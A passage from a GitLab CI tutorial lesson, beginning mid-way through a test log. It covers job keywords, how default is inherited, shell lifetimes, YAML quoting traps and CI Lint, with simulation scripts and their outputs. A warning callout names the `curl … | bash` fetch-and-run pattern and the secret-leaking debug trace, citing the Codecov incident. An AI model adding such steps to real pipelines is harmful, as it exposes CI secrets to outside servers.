✔ hai lịch chồng giờ thì trùng (0.420166ms)
✔ lịch nối đuôi nhau thì không trùng (0.0765ms)
ℹ tests 2
ℹ suites 0
ℹ pass 2
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 83.935792
mã thoát: 0
== job smoke (lệnh của before_script + script)
v26.8.1
11.19.0
200 /health
200 /api/phong
200 /api/trung?phong=A1&amp;tu=8&amp;den=10
SMOKE OK
curl: (7) Failed to connect to 127.0.0.1 port 20410 after 0 ms: Couldn't connect to server
mã thoát: 0</div>
<p>Both jobs exit with code 0. The line <code>curl: (7) Failed to connect</code> appears <em>after</em> <code>SMOKE OK</code>, but that is not the order things happened. The program prints all of <strong>stdout</strong> (the normal output stream) and only then <strong>stderr</strong> (the error stream), with <code>r.stdout + r.stderr</code>, so this line is pushed to the end. In reality it happened <em>before</em> the three <code>200</code> lines:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">start the app</span><span class="lz-d">smoke.sh runs node in the background; the app is not listening yet.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">first probe is refused</span><span class="lz-d">curl writes "(7) Failed to connect" to stderr and retries by itself.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">the app is listening</span><span class="lz-d">Three paths return 200, printed to stdout, then SMOKE OK.</span></div>
</div>
<p>That line does not turn the job red. When reading CI logs, look at the exit code, not just the word "Failed".</p>
<p>For a closer rehearsal, run inside the real <code>node:22</code> image on a temporary clone:</p>
<pre><code class="language-bash">d="$(mktemp -d)"
git clone -q . "$d"                 <span class="tok-comment"># only committed files, like a runner</span>
docker run --rm -v "$d":/app -w /app node:22 &#92;
  bash -eo pipefail -c 'node --version; npm ci; npm test; ./ci/smoke.sh'</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine is not allowed to use Docker) — on your machine you should see:</strong> a Node 22 version, <code>npm ci</code> without errors, two passing tests and the line <code>SMOKE OK</code>. <strong>Done when:</strong> <code>echo $?</code> right after prints 0. This is still only an approximation: a runner also sets variables and fetches code in its own way.</p></div>
<p>Has the CI file reached GitLab yet? No. Commit it and push:</p>
<pre><code class="language-bash">git add .gitlab-ci.yml
git commit -m "ci: job test chay npm ci"
git push origin thu-6-2</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — on your machine you should see:</strong> under Build → Pipelines a new pipeline with two columns, <code>test</code> and <code>smoke</code>; the <code>test</code> log shows the <code>node:22</code> image being used, then the Node version, then <code>npm ci</code>, then the test results; the last <code>after_script</code> line names the job and the status <code>success</code>. <strong>Done when:</strong> both jobs are green. If a job stays <em>pending</em>, check the tag and the runner status.</p></div>

<h3>image: the job's toolkit</h3>
<p><code>image</code> tells the runner which image to create the container from. It matters for container-based executors (Docker, Kubernetes). The <code>shell</code> executor runs directly on the machine, so no image is used (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">lesson 6.3</a>). A job without <code>image</code> gets the default image you set at registration (<code>node:22</code> in lesson 0.1); on someone else's runner you do not know in advance.</p>
<table>
<thead><tr><th>Written as</th><th>Meaning</th><th>Use when</th></tr></thead>
<tbody>
<tr><td><code>image: node</code></td><td>The <code>latest</code> tag, changes without notice</td><td>Avoid</td></tr>
<tr><td><code>image: node:22</code></td><td>The 22 line; patch releases inside still change</td><td>Normal level for CI</td></tr>
<tr><td><code>image: node:22@sha256:…</code></td><td>Digest (a hash of the image content): exactly one image, forever</td><td>Jobs with secrets, release builds</td></tr>
<tr><td><code>image:</code> + <code>name:</code> + <code>entrypoint: [""]</code></td><td>Removes the image's built-in start command</td><td>A "single tool" image that will not let the runner open a shell</td></tr>
</tbody>
</table>
<p>Why tags move and digests do not was covered in <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">Docker 3.2</a>. An often forgotten requirement: per the documentation, a job image needs <code>sh</code> or <code>bash</code>, plus <code>grep</code>. A very stripped-down image (one without a shell) cannot run <code>script</code>. And the commands you call must exist in the image: <code>smoke.sh</code> needs <code>curl</code>, and switching to a slimmer image may lose it.</p>

<h3>default: write once; a job's own key REPLACES it entirely</h3>
<p>The most important rule here: <strong>default is not merged with the job</strong>. If a job declares a keyword, the default for that keyword is dropped completely. Command lists are not appended either. The example <code>vi-du-default.yml</code> has four jobs, each a different case:</p>
<pre><code class="language-yaml">default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - npm ci
  after_script:
    - echo "xong"

test:
  script:
    - npm test

lint:
  before_script:
    - node --version
  script:
    - node --check src/server.mjs

kiem-shell:
  image: koalaman/shellcheck-alpine:v0.11.0
  before_script: []
  script:
    - shellcheck ci/*.sh

thong-bao:
  inherit:
    default: [tags]
  image: alpine:3.22
  script:
    - echo "pipeline da chay"</code></pre>
<p><code>02-gop-default.mjs</code> simulates that rule and prints each job's final configuration (in the output, "của job" means from the job, "từ default" from default, "không có" none):</p>
<pre><code class="language-javascript">// SIMULATION: what each job really has after "default" is applied.
// Usage: node 02-gop-default.mjs &lt;a .gitlab-ci.yml file&gt;
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2] ?? 'vi-du-default.yml';
const y = yaml.load(fs.readFileSync(tep, 'utf8'));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (default, inherit:default)');

const toanCuc = ['stages', 'default', 'variables', 'include', 'workflow'];
const khoa = ['image', 'tags', 'before_script', 'after_script'];
const macDinh = y.default ?? {};

for (const [ten, job] of Object.entries(y)) {
  if (toanCuc.includes(ten) || ten.startsWith('.')) continue; // hidden jobs do not run
  const thua = job.inherit?.default ?? true;
  console.log(&#96;job &#36;{ten}&#96;);
  for (const k of khoa) {
    let giaTri;
    let tu;
    if (k in job) {
      [giaTri, tu] = [job[k], 'của job']; // declared by the job: REPLACES the whole key, no merge
    } else if (k in macDinh &amp;&amp; (thua === true || (Array.isArray(thua) &amp;&amp; thua.includes(k)))) {
      [giaTri, tu] = [macDinh[k], 'từ default'];
    } else {
      [giaTri, tu] = [undefined, 'không có'];
    }
    console.log(&#96;  &#36;{k.padEnd(13)} &#36;{JSON.stringify(giaTri) ?? '-'}  (&#36;{tu})&#96;);
  }
}</code></pre>
<pre><code class="language-bash">node 02-gop-default.mjs vi-du-default.yml</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (default, inherit:default)
job test
  image         "node:22"  (từ default)
  tags          ["jgc-lab"]  (từ default)
  before_script ["npm ci"]  (từ default)
  after_script  ["echo &#92;"xong&#92;""]  (từ default)
job lint
  image         "node:22"  (từ default)
  tags          ["jgc-lab"]  (từ default)
  before_script ["node --version"]  (của job)
  after_script  ["echo &#92;"xong&#92;""]  (từ default)
job kiem-shell
  image         "koalaman/shellcheck-alpine:v0.11.0"  (của job)
  tags          ["jgc-lab"]  (từ default)
  before_script []  (của job)
  after_script  ["echo &#92;"xong&#92;""]  (từ default)
job thong-bao
  image         "alpine:3.22"  (của job)
  tags          ["jgc-lab"]  (từ default)
  before_script -  (không có)
  after_script  -  (không có)</div>
<ul>
<li><code>test</code>: declares nothing, receives all four from default.</li>
<li><code>lint</code>: has its own <code>before_script</code>, so <code>npm ci</code> <strong>disappears</strong>. Image and <code>after_script</code> are still inherited.</li>
<li><code>kiem-shell</code> (shell check): <code>before_script: []</code> (an empty list) switches the preparation off, because the shellcheck image has no npm.</li>
<li><code>thong-bao</code> (notify): <code>inherit: default: [tags]</code> takes only <code>tags</code>. <code>inherit: default: false</code> takes nothing, not even the tag, and the job may stay pending on a runner that only accepts tagged jobs.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I add one before_script line to a job and it runs after the shared before_script".</strong> Wrong. It replaces it. A typical symptom: a job that just gained one preparation command goes red because <code>node_modules</code> is missing. Avoid it by copying the shared commands into the job, or by keeping them in a template and <em>inserting</em> them into the job's list with <code>!reference</code> (as in the example just below), and check the Full configuration tab before pushing.</p></div>
<p><code>.chuan-bi</code> ("preparation") is a hidden job holding the shared commands. The line <code>!reference [.chuan-bi, before_script]</code> means "put the <code>before_script</code> list of <code>.chuan-bi</code> here":</p>
<pre><code class="language-yaml">.chuan-bi:
  before_script:
    - npm ci

lint:
  before_script:
    - !reference [.chuan-bi, before_script]
    - node --version
  script:
    - node --check src/server.mjs</code></pre>
<p>Job <code>lint</code> runs <code>npm ci</code>, then <code>node --version</code>, then its <code>script</code>. A YAML anchor (label with <code>&amp;</code>, reuse with <code>*</code>) can insert commands the same way, but only within one file; <code>!reference</code> also works with files pulled in by <code>include</code>.</p>
<div class="callout warn"><p><strong><code>extends</code> does not solve this trap.</strong> <code>extends</code> (a job inheriting from a template) merges <em>maps</em> (key: value pairs, such as <code>variables</code>) but replaces whole <em>arrays</em> (lists, such as <code>before_script</code>). A job that has both <code>extends: .chuan-bi</code> and its own <code>before_script</code> still loses <code>npm ci</code>. More in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>.</p></div>
<p>You will meet older files that put <code>image:</code>, <code>before_script:</code> or <code>cache:</code> at the very top level, outside <code>default</code>. The documentation marks that as <em>deprecated</em> (outdated: still works, do not write it in new code). When fixing a red pipeline, do not tidy it up in the same merge request.</p>

<h3>before_script, script, after_script: two shells, not three</h3>
<p><code>before_script</code> and <code>script</code> are joined and run in <em>one</em> shell (the command interpreter). Variables you <code>export</code> and directories you <code>cd</code> into persist. <code>after_script</code> runs in a <em>new</em> shell. <code>03-shell.mjs</code> simulates four situations with real bash:</p>
<pre><code class="language-javascript">// SIMULATION of a job life cycle with REAL local bash: before_script + script share one
// shell, after_script gets a new shell. NOT GitLab Runner.
import { spawnSync } from 'node:child_process';

console.log('MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/yaml/script');

const bash = (lenh, bien = {}) =&gt; spawnSync('bash', ['-eo', 'pipefail', '-c', lenh.join('&#92;n')],
  { encoding: 'utf8', env: { PATH: process.env.PATH, ...bien } });
const in_ = (r) =&gt; { for (const d of (r.stdout + r.stderr).trim().split('&#92;n')) if (d) console.log(&#96;  | &#36;{d}&#96;); };

function job(ten, { before_script, script, after_script }) {
  console.log(&#96;== &#36;{ten}&#96;);
  const chinh = bash([...before_script, ...script]);
  in_(chinh);
  const trangThai = chinh.status === 0 ? 'success' : 'failed';
  const sau = bash(after_script, { CI_JOB_STATUS: trangThai });
  in_(sau);
  console.log(&#96;  after_script thoát &#36;{sau.status}; kết quả job: &#36;{trangThai}&#96;);
}

const chung = {
  before_script: ['export APP=labflow', 'echo "before: chuan bi $APP"'],
  script: ['echo "script: test $APP"', 'echo "script: xong"'],
  after_script: ['echo "after: APP=[&#36;{APP:-}] trang thai=$CI_JOB_STATUS"'],
};
job('1. mọi lệnh đều ổn', chung);
job('2. một lệnh trong script hỏng', { ...chung,
  script: ['echo "script: bat dau"', 'false', 'echo "dong nay khong bao gio in"'] });
job('3. before_script hỏng', { ...chung, before_script: ['echo "before: bat dau"', 'false'] });
job('4. after_script tự hỏng', { ...chung, after_script: ['echo "after: don dep"', 'false'] });</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/yaml/script
== 1. mọi lệnh đều ổn
  | before: chuan bi labflow
  | script: test labflow
  | script: xong
  | after: APP=[] trang thai=success
  after_script thoát 0; kết quả job: success
== 2. một lệnh trong script hỏng
  | before: chuan bi labflow
  | script: bat dau
  | after: APP=[] trang thai=failed
  after_script thoát 0; kết quả job: failed
== 3. before_script hỏng
  | before: bat dau
  | after: APP=[] trang thai=failed
  after_script thoát 0; kết quả job: failed
== 4. after_script tự hỏng
  | before: chuan bi labflow
  | script: test labflow
  | script: xong
  | after: don dep
  after_script thoát 1; kết quả job: success</div>
<p>Reading the four blocks:</p>
<ul>
<li>Block 1 (all commands succeed): <code>after_script</code> prints <code>APP=[]</code>. The exported variable did not travel.</li>
<li>Block 2 (a script command fails): <code>false</code> stops everything, the next line never prints; <code>after_script</code> still runs and sees <code>failed</code>.</li>
<li>Block 3 (before_script fails): <code>script</code> never runs, because that single shell has already stopped.</li>
<li>Block 4 (after_script fails): the job is still <code>success</code>.</li>
</ul>
<p><code>$CI_JOB_STATUS</code> is <code>success</code>, <code>failed</code> or <code>canceled</code> and is meant for <code>after_script</code>. The simulation skips cancellation and timeouts. Per the real documentation:</p>
<table>
<thead><tr><th>What happens</th><th>Does after_script run?</th></tr></thead>
<tbody>
<tr><td>script succeeds</td><td>Yes</td></tr>
<tr><td>script fails (failure type <code>script_failure</code>)</td><td>Yes</td></tr>
<tr><td>A user cancels while before_script/script is running</td><td>Yes (a force cancel skips it)</td></tr>
<tr><td>The job times out</td><td>Not by default</td></tr>
<tr><td>Other failure types (e.g. a runner system failure)</td><td>No</td></tr>
</tbody>
</table>
<p><code>after_script</code> has its own time limit, 5 minutes by default, changed with <code>RUNNER_AFTER_SCRIPT_TIMEOUT</code>. For it to run when a job overruns, the documentation says to set <code>RUNNER_SCRIPT_TIMEOUT</code> below the job timeout. The project's default job timeout is 60 minutes.</p>
<div class="callout danger"><p><strong>Do not put anything critical in after_script.</strong> Rollback (returning to the previous version), releasing a lock, deleting billable resources: it may not run, and if it fails the job does not turn red. Treat it as a "nice if it happens" place for tidying up and printing debugging information.</p></div>

<h3>YAML traps in script: a colon turns a command into something else</h3>
<p>Every item of <code>script</code> must be a string. But YAML reads <code>": "</code> (colon then space) as "key: value". The file <code>bay-yaml.yml</code>:</p>
<pre><code class="language-yaml">vi-du:
  script:
    - echo "Status: ok"
    - echo Status: ok
    - 'echo "Status: ok"'
    - echo xong # dong chu thich
    - |
      echo "dong 1"
      echo "dong 2"
    - &gt;
      echo "mot cau
      viet thanh hai dong"</code></pre>
<pre><code class="language-javascript">// REAL js-yaml: what a YAML reader sees in each script item.
import fs from 'node:fs';
import yaml from 'js-yaml';

const y = yaml.load(fs.readFileSync('bay-yaml.yml', 'utf8'));
y['vi-du'].script.forEach((muc, i) =&gt; {
  const kieu = typeof muc === 'string' ? 'chuỗi' : 'ĐỐI TƯỢNG';
  console.log(&#96;&#36;{i + 1}. &#36;{kieu.padEnd(9)} &#36;{JSON.stringify(muc)}&#96;);
});

try {
  yaml.load('test:&#92;n  script: [npm test]&#92;ntest:&#92;n  script: [echo hai]&#92;n');
} catch (e) {
  console.log(&#96;hai job trùng tên "test": js-yaml báo &#36;{e.reason}&#96;);
}</code></pre>
<div class="out">1. ĐỐI TƯỢNG {"echo &#92;"Status":"ok&#92;""}
2. ĐỐI TƯỢNG {"echo Status":"ok"}
3. chuỗi     "echo &#92;"Status: ok&#92;""
4. chuỗi     "echo xong"
5. chuỗi     "echo &#92;"dong 1&#92;"&#92;necho &#92;"dong 2&#92;"&#92;n"
6. chuỗi     "echo &#92;"mot cau viet thanh hai dong&#92;"&#92;n"
hai job trùng tên "test": js-yaml báo duplicated mapping key</div>
<p>Lines 1 and 2 are no longer commands but objects ("ĐỐI TƯỢNG"; "chuỗi" means string). Double quotes in the <em>middle</em> of a line do not help, because YAML only treats it as a quoted string when the quote comes <em>first</em>. The fix is to wrap the whole command in single quotes (line 3). Line 4 loses everything after <code>#</code>. The <code>|</code> marker keeps each line as its own command, while <code>&gt;</code> folds lines into one. The last line shows js-yaml rejecting a duplicate key; GitLab uses a different YAML reader and, as noted above, the documentation only says it is hard to predict which job survives. Do not count on getting an error.</p>

<h3>CI Lint and the pipeline editor: check before spending a run</h3>
<p>There are three layers of checking, each catching what the previous one misses:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">YAML syntax</div><div class="lz-nsub">Indentation, brackets, quotes. Any YAML reader can do it.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">GitLab's rules (CI Lint)</div><div class="lz-nsub">Keyword names and types, stages exist, needs points at real jobs, included files merge.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">A real run on a runner</div><div class="lz-nsub">Does the image exist, is the command in it, is there a runner with the tag, do the tests pass.</div></div></div>
</div>
<p>To see the gap between layers 1 and 2, here is a deliberately broken <code>sai.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">image: node:22

stages: [test, deploy]

test:
  stage: test
  scripts:
    - npm test

build:
  stage: build
  script:
    - echo build

smoke:
  stage: test
  script:
    - echo Status: ok

deploy:
  stage: deploy
  needs: [Test]
  script:
    - echo deploy</code></pre>
<p>js-yaml reads it happily. <code>05-soat.mjs</code> imitates a few layer-2 checks (the messages are this lesson's own, in Vietnamese, not GitLab's):</p>
<pre><code class="language-javascript">// SIMULATION of a few SEMANTIC checks that "the YAML parses" misses. Messages are this lesson's,
// not GitLab's. For a real verdict use CI Lint.
// Usage: node 05-soat.mjs &lt;a .gitlab-ci.yml file&gt;
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2] ?? 'sai.gitlab-ci.yml';
const y = yaml.load(fs.readFileSync(tep, 'utf8'));
console.log('MÔ PHỎNG (không phải CI Lint thật) — quy tắc theo docs.gitlab.com/ci/yaml');
console.log(&#96;tệp: &#36;{tep}&#96;);
console.log(&#96;js-yaml đọc được, khoá cấp ngoài: &#36;{Object.keys(y).join(', ')}&#96;);

const toanCuc = ['stages', 'default', 'variables', 'include', 'workflow'];
const cuCapNgoai = ['image', 'services', 'cache', 'before_script', 'after_script'];
const stages = ['.pre', ...(y.stages ?? ['build', 'test', 'deploy']), '.post'];
const jobs = Object.entries(y)
  .filter(([t]) =&gt; !toanCuc.includes(t) &amp;&amp; !cuCapNgoai.includes(t) &amp;&amp; !t.startsWith('.'));
const tenJob = jobs.map(([t]) =&gt; t);
const loi = [];

for (const k of cuCapNgoai) if (k in y) loi.push(&#96;cảnh báo: "&#36;{k}" ở cấp ngoài đã bị đánh dấu lỗi thời, đưa vào default&#96;);
for (const [ten, j] of jobs) {
  if (!j.script &amp;&amp; !j.trigger &amp;&amp; !j.extends) loi.push(&#96;&#36;{ten}: thiếu script (hoặc trigger)&#96;);
  if (!stages.includes(j.stage ?? 'test')) loi.push(&#96;&#36;{ten}: stage "&#36;{j.stage}" không có trong stages&#96;);
  for (const dong of [j.script ?? []].flat(2)) {
    if (typeof dong !== 'string') loi.push(&#96;&#36;{ten}: một dòng script không phải chuỗi: &#36;{JSON.stringify(dong)}&#96;);
  }
  for (const n of j.needs ?? []) {
    const can = typeof n === 'string' ? n : n.job;
    if (!tenJob.includes(can)) loi.push(&#96;&#36;{ten}: needs "&#36;{can}" nhưng không có job tên đó&#96;);
  }
}
console.log(loi.length ? loi.map((l) =&gt; &#96;- &#36;{l}&#96;).join('&#92;n') : '- không thấy lỗi trong các phép soát này');</code></pre>
<pre><code class="language-bash">node 05-soat.mjs sai.gitlab-ci.yml
node 05-soat.mjs .gitlab-ci.yml</code></pre>
<div class="out">MÔ PHỎNG (không phải CI Lint thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: sai.gitlab-ci.yml
js-yaml đọc được, khoá cấp ngoài: image, stages, test, build, smoke, deploy
- cảnh báo: "image" ở cấp ngoài đã bị đánh dấu lỗi thời, đưa vào default
- test: thiếu script (hoặc trigger)
- build: stage "build" không có trong stages
- smoke: một dòng script không phải chuỗi: {"echo Status":"ok"}
- deploy: needs "Test" nhưng không có job tên đó
MÔ PHỎNG (không phải CI Lint thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: .gitlab-ci.yml
js-yaml đọc được, khoá cấp ngoài: stages, default, variables, test, smoke
- không thấy lỗi trong các phép soát này</div>
<p>In order, the findings are: a top-level <code>image</code> is deprecated; <code>test</code> has no script (it was typed <code>scripts</code>); stage <code>build</code> is not listed; one script line is not a string; <code>needs: [Test]</code> names no existing job, since job names are case-sensitive.</p>

<p>The <strong>pipeline editor</strong> (the web editor for pipelines) is under <strong>Build → Pipeline editor</strong>. It has four tabs:</p>
<table>
<thead><tr><th>Tab</th><th>Purpose</th></tr></thead>
<tbody>
<tr><td><strong>Edit</strong></td><td>Change the file; syntax is checked continuously as you type.</td></tr>
<tr><td><strong>Visualize</strong></td><td>A picture of stages, jobs and <code>needs</code> lines.</td></tr>
<tr><td><strong>Validate</strong></td><td>Pick a run source and validate: simulates creating the pipeline. CI Lint for a pasted sample is here too.</td></tr>
<tr><td><strong>Full configuration</strong></td><td>The file after merging <code>include</code>, <code>extends</code> and anchors (reused fragments). <code>rules</code> are evaluated as a push to the default branch.</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong>The editor's commit box defaults to the default branch.</strong> Experiment on the web and press commit without changing the branch and you push straight to <code>main</code> (if you are allowed to). Rename the branch first.</p></div>
<p>To check from the command line, GitLab has a CI Lint API. The token (an access string) is read into a variable, never typed into the command:</p>
<pre><code class="language-bash">read -rs GITLAB_TOKEN        <span class="tok-comment"># paste the token and press Enter; nothing is shown</span>
PROJECT_ID=12345             <span class="tok-comment"># the numeric ID on the project's main page</span>
TEP=.gitlab-ci.yml           <span class="tok-comment"># the file to check</span>
jq --null-input --arg yaml "$(&lt;"$TEP")" '{content: $yaml}' |
  curl -sS --request POST &#92;
    --header "PRIVATE-TOKEN: $GITLAB_TOKEN" &#92;
    --header "Content-Type: application/json" &#92;
    --data @- "https://gitlab.com/api/v4/projects/$PROJECT_ID/ci/lint" |
  jq '{valid, errors, warnings}'</code></pre>
<p>The first run checks the correct file. To check the broken one, change <code>TEP</code> and run the whole <code>jq … | curl … | jq …</code> command above again, still inside <code>jgc-lab/labflow</code>. That file must already be saved in <code>jgc-lab/b62</code> (Practice step 1) and still contain its errors, that is, before step 4:</p>
<pre><code class="language-bash">TEP=../b62/sai.gitlab-ci.yml   <span class="tok-comment"># path relative to jgc-lab/labflow</span>
<span class="tok-comment"># re-run the jq … | curl … | jq … command above, THEN remove the token:</span>
unset GITLAB_TOKEN</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not call GitLab) — on your machine you should see:</strong> a JSON object with <code>valid</code> equal to <code>true</code> and empty <code>errors</code> for the correct file; for <code>sai.gitlab-ci.yml</code>, <code>valid</code> is <code>false</code> and <code>errors</code> has entries. You need a token allowed to call the project API (usually the <code>api</code> scope; check the documentation). <strong>Done when:</strong> the two files give two different <code>valid</code> values.</p></div>
<p>If <code>glab</code> (GitLab's command-line tool) is installed and logged in, <code>glab ci lint</code> does the same job; add <code>--dry-run</code> to simulate pipeline creation.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "CI Lint is green, so the pipeline will be green".</strong> Lint runs none of your commands. A mistyped image name, a missing <code>curl</code>, a wrong runner tag or a forgotten lockfile all slip past layer 2. Treat Lint as the first gate, then still push to a trial branch and read the job logs.</p></div>

<h3>When a job is red: what to read, and what not to switch on</h3>
<p>Open the job log and go in order: which runner took it, which image was pulled, the last command printed before the error, the exit code. This triage is the same as <a href="/courses/github-actions/learn?lessonSlug=ga-8-4-thu-tu-doc">reading a red CI run</a> on GitHub. Two handy keywords to merely recognise here: <code>timeout</code> (the job's time limit) and <code>retry</code> (re-run up to 2 times, default 0); details in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">lesson 7.5</a>.</p>
<div class="callout danger"><p><strong>The attacker's view: logs and downloaded scripts.</strong> <code>CI_DEBUG_TRACE: "true"</code> prints every detail, including the content of <em>all variables and secrets</em> the job has; the documentation calls it a serious security risk. Do not enable it on a project where many people can read logs. And a <code>before_script</code> such as <code>curl … | bash</code> hands command execution to someone else's server. In 2021 Codecov's Bash Uploader script was modified to send CI environment variables outside, and customers had to rotate all their secrets. Defence: use images that already contain the tools, pin versions, verify the checksum of downloaded files.</p></div>

<h3>cuongthai.com: what this file would replace</h3>
<div class="note-ct"><p>cuongthai.com uses GitHub Actions only for lint and typecheck, while deployment runs through the <code>deploy-nha.sh</code> script. The jobs in this lesson are the same kind of work: running checks on a clean machine. There is no reason to move to GitLab today. The idea worth carrying over is "green at one layer is not green at the next": on 18/08/2026 the backend image built green, pushed green, swapped green, then restarted forever and the API returned 502 for about seven minutes. A green CI Lint is also just one layer.</p></div>
<p>When a VPS plus a script is still enough: one person, few deployments, nobody needs to review the build commands. When a <code>.gitlab-ci.yml</code> earns its place: several people push code, every merge request must be tested in the same environment, and you need a record of who ran what.</p>

<h3>How companies do it</h3>
<ul>
<li><code>.gitlab-ci.yml</code> changes through merge requests; reviewers also read the Full configuration tab because the real job may come from an <code>include</code>.</li>
<li>Images are pinned at least to a version line, sensitive jobs to a digest; many companies pull from an internal registry instead of Docker Hub directly.</li>
<li><code>default</code> is kept small and clear. Long commands move into scripts in the repository (like <code>ci/smoke.sh</code>) so they run on a laptop and can be checked with shellcheck.</li>
<li>Interns are often asked to fix a red job, add a lint job, or move deprecated top-level keys into <code>default</code>. First step: find out what the red job inherits from <code>default</code> and <code>include</code>.</li>
</ul>

<h3>Interviewers will ask</h3>
<p><strong>Intern/fresher — "What is the minimum a GitLab job needs?"</strong> Sample answer: a name and <code>script</code> (or <code>trigger</code>); without <code>stage</code> it goes to <code>test</code>; and a runner whose tags match. <em>Follow-up:</em> "What does a job without image run on?" (the docker executor's default image; a shell executor runs on the machine). <em>Common mistake:</em> claiming <code>stages</code> and <code>image</code> are mandatory.</p>
<p><strong>Intern/fresher — "default has a before_script and so does the job. What happens?"</strong> Sample answer: the job's replaces it entirely, no appending. <em>Follow-up:</em> "How does a job take nothing from default?" (<code>inherit: default: false</code>, or override each key). <em>Common mistake:</em> "both run, shared first".</p>
<p><strong>1–2 years — "How does after_script differ from script, and would you roll back there?"</strong> Sample answer: separate shell, no exported variables, its failure does not change the job result, it is skipped for some failure types and by default on timeout; rollback should be an explicit step or job whose failure is visible. <em>Follow-up:</em> "So what is after_script good for?" (temporary cleanup, debugging output). <em>Common mistake:</em> treating it as an absolutely guaranteed <code>finally</code>.</p>
<p><strong>3+ years — "How do you stop a CI change from turning every consuming project red?"</strong> Sample answer: shared configuration is versioned and pinned; the template project has its own test pipeline; lint and simulate through the API before releasing; upgrade projects one at a time. <em>Follow-up:</em> "Is a green lint enough?" (no, run it for real on a sample project). <em>Common mistake:</em> editing the branch everyone points at.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Create <code>jgc-lab/b62</code>, save <code>vi-du-default.yml</code>, <code>02-gop-default.mjs</code>, <code>sai.gitlab-ci.yml</code> and <code>05-soat.mjs</code>, then run both programs.</li>
<li>Delete the <code>before_script: []</code> line of job <code>kiem-shell</code> and run <code>02-gop-default.mjs</code> again. Predict what it receives first.</li>
<li>Change <code>default: [tags]</code> of job <code>thong-bao</code> to <code>default: false</code> and run again.</li>
<li>Fix <code>sai.gitlab-ci.yml</code> until <code>05-soat.mjs</code> reports nothing.</li>
<li>If you have a GitLab project: paste the fixed version into Validate → CI Lint and compare with the simulation.</li>
</ol>
<p><strong>Done when:</strong> in step 2 job <code>kiem-shell</code> shows <code>before_script ["npm ci"]  (từ default)</code> (and you can say why that job would go red on a runner); in step 3 the <code>tags</code> line of <code>thong-bao</code> becomes <code>(không có)</code>; step 4 prints <code>- không thấy lỗi trong các phép soát này</code>.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">job</span><span class="v">A unit that runs on one runner and ends green or red.</span></div>
<div class="kv"><span class="k">stage</span><span class="v">A group of jobs; by default the next stage waits for every job of the previous one to succeed.</span></div>
<div class="kv"><span class="k">image</span><span class="v">The mould for the job's environment.</span></div>
<div class="kv"><span class="k">default</span><span class="v">Values a job receives when it does not declare that keyword itself.</span></div>
<div class="kv"><span class="k">lockfile</span><span class="v">package-lock.json; npm ci requires it.</span></div>
<div class="kv"><span class="k">exit code</span><span class="v">0 means success, anything else failure.</span></div>
<div class="kv"><span class="k">CI Lint</span><span class="v">Checks the file against GitLab's rules without running commands.</span></div>
<div class="kv"><span class="k">deprecated</span><span class="v">Still works but should not be used in new code.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>A top-level key that is not a global keyword is a job; a normal job must have <code>script</code>.</li>
<li><code>npm ci</code> needs a lockfile in sync with <code>package.json</code>, and removes the old <code>node_modules</code>.</li>
<li><code>image</code> chooses the environment for container executors; pin a version, never leave <code>latest</code>.</li>
<li><code>default</code> does not merge: a keyword declared by the job replaces the whole default.</li>
<li><code>before_script</code> and <code>script</code> share a shell; <code>after_script</code> is separate, does not change the job result and does not always run.</li>
<li>Readable YAML, a green Lint and a green real run are three different things.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">Look up default, inherit, image, script, before_script, after_script.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/script/" target="_blank" rel="noopener">
  <span class="lc-ico">⌨</span>
  <span class="lc-body"><span class="lc-title">GitLab — Scripts and job logs</span><span class="lc-sub">Writing script lines, quoting, multi-line commands.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/lint/" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">GitLab — Validate CI/CD configuration</span><span class="lc-sub">Where CI Lint lives and how pipeline simulation works.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipeline_editor/" target="_blank" rel="noopener">
  <span class="lc-ico">🖊</span>
